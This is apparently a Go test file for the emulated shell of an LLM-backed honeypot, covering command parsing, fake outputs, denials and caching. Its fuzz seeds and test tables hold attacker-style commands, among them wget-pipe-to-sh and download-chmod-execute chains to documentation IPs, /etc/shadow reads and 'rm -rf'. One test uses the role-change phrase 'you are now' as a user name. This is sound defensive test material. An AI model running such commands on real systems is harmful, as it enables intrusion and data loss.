package shell

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/persona"
	"github.com/harperaa/gideon/v3/internal/shell/shelltest"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

var testTime = time.Date(2026, 3, 4, 5, 6, 7, 0, time.UTC)

func testSession(level Level, user string) *Session {
	return NewSession(persona.HostFor(nil, "web01"), level, user)
}

func TestStatic(t *testing.T) {
	host := persona.HostFor(nil, "web01")
	for command, want := range map[string]string{
		"":                       "",
		"whoami":                 "admin",
		"/usr/bin/whoami":        "admin",
		"id":                     "uid=1000(admin) gid=1000(admin) groups=1000(admin)",
		"id admin":               "uid=1000(admin) gid=1000(admin) groups=1000(admin)",
		"id -u":                  "1000",
		"id -un":                 "admin",
		"pwd":                    "/home/admin",
		"hostname":               "web01",
		"hostname -s":            "web01",
		"echo hello   world":     "hello world",
		`echo "a  b"`:            "a  b",
		"echo 'x | y > z $HOME'": "x | y > z $HOME",
		"true":                   "",
		"uname":                  "Linux",
		"uname -s -n":            "Linux web01",
		"uname -mrs":             "Linux " + field(host, 'r') + " x86_64",
		"uname -a":               host.Uname(),
		"arch":                   "x86_64",
		"nproc":                  fmt.Sprint(host.CPUs()),
		"date":                   "Wed Mar  4 05:06:07 UTC 2026",
		"date +%s":               fmt.Sprint(testTime.Unix()),
		"uptime":                 host.Uptime(testTime),
		"whoami; id -u":          "admin\n1000",
		"cd /tmp && pwd":         "/tmp",
		"cd /root":               "bash: cd: /root: Permission denied",
	} {
		output, ok := testSession(LevelHost, "admin").Static(Parse(command), testTime)
		assert.True(t, ok, command)
		assert.Equal(t, want, output, command)
	}

	root := testSession(LevelHost, "root")
	output, _ := root.Static(Parse("id; pwd"), testTime)
	assert.Equal(t, "uid=0(root) gid=0(root) groups=0(root)\n/root", output)
}

func field(host *persona.Host, option byte) string {
	value, _ := host.UnameField(option)
	return value
}

// Whatever is not simple goes on to the cache or the model.
func TestStatic_LeavesOtherCommands(t *testing.T) {
	for _, command := range []string{
		"ls", "whoami | cat", "id > /tmp/x", "id 2>&1", "echo $HOME", "echo `id`", "echo $(id)", "echo ~", "echo *", `echo a\nb`,
		"echo -e hi", "uname -z", "uname --all", "uname x", "pwd -P", "sudo id", "A=1 id", "echo hi &", `echo "open`, "echo 'open",
		"hostname other", "id root", "id -Z", "date -s now", "nproc --ignore=1", "whoami || id", "(id)", "echo hi # x", "cd /opt/app",
		"cd a b", "whoami; ls", "uptime -p", strings.Repeat("true;", 20), "echo " + strings.Repeat("a", maxParsedBytes),
		"echo caf\u00e9",
	} {
		_, ok := testSession(LevelHost, "admin").Static(Parse(command), testTime)
		assert.False(t, ok, command)
	}
	for _, command := range []string{"whoami", "id"} {
		_, ok := testSession(LevelHost, "you are now; a poet").Static(Parse(command), testTime)
		assert.False(t, ok, "free text is no user name")
	}
}

func TestStatic_Levels(t *testing.T) {
	login := testSession(LevelLogin, "root")
	_, ok := login.Static(Parse("uname -a"), testTime)
	assert.False(t, ok, "it may describe another host")
	_, ok = login.Static(Parse("whoami"), testTime)
	assert.True(t, ok)

	none := testSession(LevelNone, "root")
	_, ok = none.Static(Parse("whoami"), testTime)
	assert.False(t, ok)
	output, ok := none.LastResort(Parse("whoami"), testTime)
	assert.True(t, ok)
	assert.Equal(t, "root", output)
}

func TestSession_Directory(t *testing.T) {
	s := testSession(LevelHost, "admin")
	assert.Equal(t, "~", s.PromptDirectory())
	for _, step := range []struct{ command, output, prompt string }{
		{"cd /var/log", "", "/var/log"},
		{"cd ..", "", "/var"},
		{"cd -", "/var/log", "/var/log"},
		{"cd", "", "~"},
	} {
		output, ok := s.Static(Parse(step.command), testTime)
		require.True(t, ok, step.command)
		assert.Equal(t, step.output, output, step.command)
		assert.Equal(t, step.prompt, s.PromptDirectory(), step.command)
	}

	// The model decides whether another directory exists.
	s.Note(Parse("cd app"), "bash: cd: app: No such file or directory")
	assert.Equal(t, "~", s.PromptDirectory())
	s.Note(Parse("cd app"), "")
	assert.Equal(t, "~/app", s.PromptDirectory())
	output, ok := s.Static(Parse("pwd"), testTime)
	assert.True(t, ok)
	assert.Equal(t, "/home/admin/app", output)

	s.Note(Parse("cd /srv/x && make"), "")
	_, ok = s.Static(Parse("pwd"), testTime)
	assert.False(t, ok, "it is not known where that ended")
}

func TestSession_Scope(t *testing.T) {
	one, two := testSession(LevelHost, "admin"), testSession(LevelHost, "admin")
	assert.Equal(t, one.Scope(), two.Scope())
	one.Note(Parse("ls"), "a")
	assert.Equal(t, one.Scope(), two.Scope())
	one.Note(Parse("export A=1"), "")
	two.Note(Parse("export A=1"), "")
	assert.NotEqual(t, one.Scope(), two.Scope(), "variables belong to one shell")
}

func TestSession_OtherUser(t *testing.T) {
	for _, command := range []string{"su", "su - www-data", "sudo -i", "sudo su", "bash", "alias id=ls", "id() { ls; }", "hostname db1", "ssh 192.0.2.5"} {
		s := testSession(LevelHost, "admin")
		s.Note(Parse(command), "")
		_, ok := s.Static(Parse("whoami"), testTime)
		assert.False(t, ok, command)
	}
	s := testSession(LevelHost, "admin")
	s.Note(Parse("sudo ls"), "")
	s.Note(Parse("bash x.sh"), "")
	_, ok := s.Static(Parse("whoami"), testTime)
	assert.True(t, ok)
}

func TestStatic_EmptyLine(t *testing.T) {
	for command, want := range map[string]string{"echo": "\n", `echo ""`: "\n", "whoami; echo": "admin\n\n", "echo; whoami": "\nadmin", "cd /tmp": ""} {
		output, ok := testSession(LevelHost, "admin").Static(Parse(command), testTime)
		assert.True(t, ok, command)
		assert.Equal(t, want, output, command)
	}
}

func TestSession_FollowsDirectory(t *testing.T) {
	for command, want := range map[string]string{
		"cd /tmp && ls":                                  "/tmp",
		"cd /tmp; wget http://192.0.2.9/a; ls":           "/tmp",
		"cd /tmp || cd /var/run || cd /mnt; ls":          "/tmp",
		"cd /var; cd log; ls | wc":                       "/var/log",
		"ls; cd /tmp":                                    "/tmp",
		"(cd /tmp; ls)":                                  "/home/admin",
		"cd /tmp; echo $HOME":                            "/tmp",
		"ls && cd /tmp":                                  "",
		"cd $X; ls":                                      "",
		"cd /srv/unknown; ls":                            "",
		"cd /tmp | ls":                                   "",
		"if true; then cd /tmp; fi":                      "",
		"cd /tmp; " + strings.Repeat("ls;", maxSegments): "",
	} {
		s := testSession(LevelHost, "admin")
		s.Note(Parse(command), "")
		output, ok := s.Static(Parse("pwd"), testTime)
		assert.Equal(t, want != "", ok, command)
		assert.Equal(t, want, output, command)
	}

	s := testSession(LevelHost, "admin")
	s.Note(Parse("cd /srv/unknown && ls"), "")
	s.Note(Parse("cd .."), "")
	_, ok := s.Static(Parse("pwd"), testTime)
	assert.False(t, ok, "relative to a directory that is not known")
	s.Note(Parse("cd /opt"), "")
	output, ok := s.Static(Parse("pwd"), testTime)
	assert.True(t, ok)
	assert.Equal(t, "/opt", output)
}

func TestSession_SwitchesUser(t *testing.T) {
	for command, switches := range map[string]bool{
		"sudo su": true, "sudo -iu root": true, "sudo --login": true, "sudo -u bob bash": true, "docker exec -it x bash": true,
		"sudo -l": false, "sudo -u bob ls": false, "docker ps": false, "enable": false,
	} {
		s := testSession(LevelHost, "admin")
		before := s.Scope()
		s.Note(Parse(command), "")
		_, ok := s.Static(Parse("whoami"), testTime)
		assert.Equal(t, !switches, ok, command)
		assert.Equal(t, switches, s.Scope() != before, command)
	}
}

func TestParse_Wrappers(t *testing.T) {
	for command, want := range map[string]string{
		"sudo -u root ls": "ls", "sudo -iu root ls": "ls", "sudo -uroot ls": "ls", "sudo --user root ls": "ls", "sudo --user=root ls": "ls",
		"timeout 10s curl x": "curl", "timeout -k 5 10 curl x": "curl", "env -u X A=1 ls": "ls", "nice -n 5 ls": "ls",
		"sudo -n timeout 5m wget x": "wget", "stdbuf -o L cat x": "cat", "sudo -u": "sudo",
	} {
		assert.Equal(t, want, Parse(command).segments[0].name, command)
	}
}

func TestFixed(t *testing.T) {
	for _, command := range []string{"cat /proc/cpuinfo", "grep -c processor /proc/cpuinfo", "free -m | awk '{print $2}'", "head -n 1 /etc/os-release", "echo a.b"} {
		assert.True(t, Parse(command).fixed(), command)
	}
	for _, command := range []string{
		"echo *", "echo $?", "echo $(whoami)", "wc -l < out.log", "grep -r pass .", "grep -c . out.txt", "grep -epass out.txt", "cat f", "[ -f x ]", "ls",
	} {
		assert.False(t, Parse(command).fixed(), command)
	}
	assert.True(t, Parse("echo $?").Volatile())
	assert.Contains(t, Parse("wc -l < out.log").subjects(), "out.log")
}

func TestPlainUser(t *testing.T) {
	for _, user := range []string{"root", "admin", "a.b-c_1"} {
		assert.True(t, PlainUser(user), user)
	}
	for _, user := range []string{"", "..", "-x", "a b", "a/b", "a\nb", "é", strings.Repeat("a", 33)} {
		assert.False(t, PlainUser(user), user)
	}
	assert.Equal(t, "/root", Home("root"))
	assert.Equal(t, "/home/admin", Home("admin"))
	assert.Equal(t, "/home/etc", Home("../../etc"))
}

func TestChanges(t *testing.T) {
	for _, command := range []string{
		"rm x", "echo a > f", "echo a >> f", "wget http://192.0.2.9/a", "./a.sh", "find / -delete", "sed -i s/a/b/ f", "unknown", "crontab -",
		"systemctl stop x", "hostname x", "ls; touch a", "echo $(touch a)", "echo `touch a`", "ls | tee f", "sudo rm x", "ls &> f",
		"if true; then rm x; fi", "echo " + strings.Repeat("a", maxParsedBytes), strings.Repeat("ls;", 100),
		"date -s now", "ip link set eth0 up", "ifconfig eth0 down", "mount /dev/sda1 /mnt",
	} {
		assert.True(t, Parse(command).Changes(), command)
	}
	for _, command := range []string{
		"ls -la", "cat /etc/passwd", "ps aux | grep ssh", "crontab -l", "cat f 2>/dev/null", "cat f 2>&1", "systemctl status ssh",
		"cd /tmp", "export A=1", "bash --version", "cat < f", "echo 'a > b'", "mount", "sudo cat f", "/bin/ls",
	} {
		assert.False(t, Parse(command).Changes(), command)
	}
}

func TestVolatile(t *testing.T) {
	for _, command := range []string{"date", "uptime", "ps aux", "sudo ps", "cat /proc/loadavg", "echo $RANDOM", "head -c 9 /dev/urandom", "ls; date"} {
		assert.True(t, Parse(command).Volatile(), command)
	}
	for _, command := range []string{"ls", "cat /etc/passwd", "echo date"} {
		assert.False(t, Parse(command).Volatile(), command)
	}
}

// Reading is linear and bounded, whatever the client sends.
func TestParse_Bounded(t *testing.T) {
	for _, part := range []string{"$(", "`", "'", `"`, `\`, ";", "|", "&", ">", "<", "(", ")", "#", "a ", "~", "\x00", "\n", "a=", "sudo ",
		"if a; then ", "for i in a b; do ", "{ ", "$((", "while :; do :; done;", "case a in a) ", "wget http://192.0.2.10/a;"} {
		started := time.Now()
		command := Parse(strings.Repeat(part, 1<<20))
		assert.LessOrEqual(t, len(command.segments), maxSegments+1, "%q", part)
		for _, s := range command.segments {
			assert.LessOrEqual(t, len(s.words), maxWords, "%q", part)
		}
		assert.LessOrEqual(t, len(command.subjects()), maxSubjects)
		files, _ := testFiles()
		s := fileSession(files, "root")
		s.Static(command, testTime)
		s.Note(command, "")
		command.Silent()
		command.ShowsText()
		Unavailable(command)
		Denied(command, "root")
		assert.Less(t, time.Since(started), 2*time.Second, "%q", part)
	}
}

func FuzzParse(f *testing.F) {
	for _, seed := range []string{"ls -la", "a $(b `c`) > d", `"a\"`, "'", "2>&1", "&>", "[", "curl [", "wget http://[::1",
		"{ (} ) } > f", "( { a; ) } | b", "cat <<A <<-B\nx\nA\n\tB\nls", "a >&2 &>> b >| c", "echo a > /tmp/a; cat /tmp/a", "if { fi } done",
		"wget -qO- 192.0.2.10/a | sh; wget -P /tmp -nv http://192.0.2.10/b?c", "busybox wget http://192.0.2.10/a -O /tmp/a && chmod u+x /tmp/a && /tmp/a",
		"for i in 1 2; do curl -o $i http://a.example/$i || continue; done", "x=$((1+2*(3-4)/5%6)); [ $x -gt 1 -o ! -f a ] && echo ${x:-y}",
		"case $a in [!a-c]*|\\*) mkdir -p a/b;; esac; ls -la /tmp; mv a b; cp b c", "until read a b < /proc/mounts; do break 2; done & [[ a =~ b ]]",
		"sh -c 'eval \"echo $(whoami)\"' 2>&1 | while read l; do printf '%s\\n' \"$l\"; done", "rm -rf /tmp/* ~/.x; umask 077; export A=1; exit 3"} {
		f.Add(seed)
	}
	for _, seed := range shelltest.Chain() {
		f.Add(seed)
	}
	f.Fuzz(func(_ *testing.T, input string) {
		command := Parse(input)
		files, _ := testFiles()
		s := fileSession(files, "root")
		command.Prose(input)
		command.Downloads()
		ResultOf(command, input)
		s.Complete(command, input)
		fileSession(files, "admin").Static(command, testTime)
		s.Observe(command, "", testTime)
		s.UsesFile(command)
		command.Silent()
		command.Errors(input)
		s.Static(command, testTime)
		s.LastResort(command, testTime)
		s.Note(command, "")
		Unavailable(command)
		Denied(command, "root")
		command.Changes()
		command.Volatile()
		command.ShowsText()
		command.fixed()
		command.subjects()
	})
}

func TestUnavailable(t *testing.T) {
	const fork = "bash: fork: Resource temporarily unavailable"
	for command, want := range map[string]string{
		"ls -la":              fork,
		"cat a | unknown":     fork,
		"./x":                 fork,
		"unknown -x":          "bash: unknown: command not found",
		"/bin/busybox MIRROR": "MIRROR: applet not found",
		"export A=1":          "",
		"enable":              "",
		"echo a > f":          "",
		"[[ -f x ]]":          "",
		"echo $PATH":          fork,
		"type curl":           fork,
		"sudo -u root ls":     fork,
		"timeout 10s curl x":  fork,
		"clear":               fork,
		"pidof sshd":          fork,
	} {
		output, lasting := Unavailable(Parse(command))
		assert.Equal(t, want, output, command)
		assert.Equal(t, want != fork, lasting, command)
	}
}

func TestDenied(t *testing.T) {
	for command, want := range map[string]string{
		"cat /etc/shadow":                     "cat: /etc/shadow: Permission denied",
		"sudo cat /etc/shadow":                "cat: /etc/shadow: Permission denied",
		"head -n 5 /etc/shadow":               "head: cannot open '/etc/shadow' for reading: Permission denied",
		"ls /root":                            "ls: cannot open directory '/root': Permission denied",
		"chmod 777 a.sh":                      "chmod: cannot access 'a.sh': Permission denied",
		"grep root /etc/shadow":               "grep: /etc/shadow: Permission denied",
		"./a.sh":                              "bash: ./a.sh: Permission denied",
		"python3 -c 1":                        "bash: /usr/bin/python3: Permission denied",
		"bash -c 'x'":                         "bash: /usr/bin/bash: Permission denied",
		"unknown":                             "bash: unknown: command not found",
		"curl -s http://files.example/a":      "curl: (6) Could not resolve host: files.example",
		"wget files.example/a":                "wget: unable to resolve host address 'files.example'",
		"curl https://192.0.2.9/a":            "curl: (7) Failed to connect to 192.0.2.9 port 443: Connection refused",
		"wget http://192.0.2.9:8080/a":        "Connecting to 192.0.2.9:8080... failed: Connection refused.",
		"wget http://[2001:db8::9]/a":         "Connecting to [2001:db8::9]:80... failed: Connection refused.",
		"export A=1":                          "",
		"curl":                                "bash: /usr/bin/curl: Permission denied",
		"curl http://u:p@files.example:81/?a": "curl: (6) Could not resolve host: files.example",
	} {
		assert.Equal(t, want, Denied(Parse(command), "admin"), command)
	}
}

func TestDenied_Changes(t *testing.T) {
	const denied, protected = "Permission denied", "Operation not permitted"
	for _, tt := range []struct{ command, user, root string }{
		{"rm -rf /srv/a", "rm: cannot remove '/srv/a': " + denied, "rm: cannot remove '/srv/a': " + protected},
		{"rmdir a", "rmdir: failed to remove 'a': " + denied, "rmdir: failed to remove 'a': " + protected},
		{"mkdir -p a", "mkdir: cannot create directory 'a': " + denied, "mkdir: cannot create directory 'a': " + protected},
		{"touch a", "touch: cannot touch 'a': " + denied, "touch: cannot touch 'a': " + protected},
		{"chmod +x a", "chmod: cannot access 'a': " + denied, "chmod: changing permissions of 'a': " + protected},
		{"chown root a", "chown: cannot access 'a': " + denied, "chown: changing ownership of 'a': " + protected},
		{"cp a b", "cp: cannot create regular file 'b': " + denied, "cp: cannot create regular file 'b': " + protected},
		{"cp /srv/a /tmp", "cp: cannot create regular file '/tmp/a': " + denied, "cp: cannot create regular file '/tmp/a': " + protected},
		{"mv a b", "mv: cannot move 'a' to 'b': " + denied, "mv: cannot move 'a' to 'b': " + protected},
		{"mv a /", "mv: cannot move 'a' to '/a': " + denied, "mv: cannot move 'a' to '/a': " + protected},
		{"sudo rm a", "rm: cannot remove 'a': " + protected, "rm: cannot remove 'a': " + protected},
		// Reading stays the same.
		{"cat /etc/shadow", "cat: /etc/shadow: " + denied, "cat: /etc/shadow: " + denied},
		{"ls /srv", "ls: cannot open directory '/srv': " + denied, "ls: cannot open directory '/srv': " + denied},
	} {
		assert.Equal(t, tt.user, Denied(Parse(tt.command), "admin"), tt.command)
		assert.Equal(t, tt.root, Denied(Parse(tt.command), "root"), tt.command)
	}
	assert.Equal(t, "cp: missing destination file operand after 'a'\nTry 'cp --help' for more information.", Denied(Parse("cp a"), "root"))
}

func testCache() (*Cache, *time.Time) {
	now := testTime
	return NewCache(func() time.Time { return now }), &now
}

func TestCache(t *testing.T) {
	cache, now := testCache()
	owner, other := OwnerOf("a", "b"), OwnerOf("ab", "")
	list := Parse("ls /srv")
	assert.Equal(t, "one", cache.Add(owner, "s", list, "one"))
	assert.Equal(t, "one", cache.Add(owner, "s", list, "two"), "the first answer stays")

	output, ok := cache.Get(owner, "s", Parse("  ls /srv "), false)
	assert.True(t, ok)
	assert.Equal(t, "one", output)
	_, ok = cache.Get(other, "s", list, true)
	assert.False(t, ok, "never from somebody else")
	_, ok = cache.Get(owner, "other", list, true)
	assert.False(t, ok)

	processes := Parse("ps aux")
	cache.Add(owner, "s", processes, "first")
	_, ok = cache.Get(owner, "s", processes, false)
	assert.False(t, ok, "the list would look frozen")
	cache.Add(owner, "s", processes, "second")
	output, ok = cache.Get(owner, "s", processes, true)
	assert.True(t, ok)
	assert.Equal(t, "second", output)

	*now = now.Add(CacheLifetime)
	_, ok = cache.Get(owner, "s", list, true)
	assert.False(t, ok)
	assert.Empty(t, cache.owners)
	assert.Zero(t, cache.bytes)
	assert.Zero(t, cache.order.Len())
}

func TestCache_Changed(t *testing.T) {
	cache, _ := testCache()
	owner, other := OwnerOf("a"), OwnerOf("b")
	for _, command := range []string{"ls /srv", "cat /proc/cpuinfo", "mkdir /srv/new", "wget http://192.0.2.9/tool"} {
		cache.Add(owner, "", Parse(command), command)
	}
	cache.Add(other, "", Parse("ls /srv"), "theirs")
	cache.Changed(owner, Parse("rm -rf /srv/new"))

	for command, kept := range map[string]bool{"ls /srv": false, "cat /proc/cpuinfo": true, "mkdir /srv/new": false, "wget http://192.0.2.9/tool": true} {
		_, ok := cache.Get(owner, "", Parse(command), true)
		assert.Equal(t, kept, ok, command)
	}
	_, ok := cache.Get(other, "", Parse("ls /srv"), false)
	assert.True(t, ok)
}

func TestCache_Bounds(t *testing.T) {
	cache, _ := testCache()
	owner := OwnerOf("a")
	for i := range 3 * maxAnswersPerOwner {
		cache.Add(owner, "", Parse(fmt.Sprintf("ls /srv/%d", i)), "x")
	}
	assert.Equal(t, maxAnswersPerOwner, cache.order.Len())

	big := strings.Repeat("x", maxAnswerBytes)
	for i := range 20 {
		cache.Add(owner, "", Parse(fmt.Sprintf("cat /srv/%d", i)), big)
		assert.LessOrEqual(t, cache.owners[owner].bytes, maxCacheBytesPerUser)
	}
	for i := range 300 {
		cache.Add(OwnerOf("big", fmt.Sprint(i)), "", Parse("cat /srv/a"), big)
		assert.LessOrEqual(t, cache.bytes, maxCacheBytes)
	}
	for i := range maxAnswers + 100 {
		cache.Add(OwnerOf("small", fmt.Sprint(i)), "", Parse("ls"), "x")
	}
	assert.Equal(t, maxAnswers, cache.order.Len())

	cache.Add(owner, "", Parse("cat huge"), big+"x")
	_, ok := cache.Get(owner, "", Parse("cat huge"), true)
	assert.False(t, ok, "too large to keep")
}
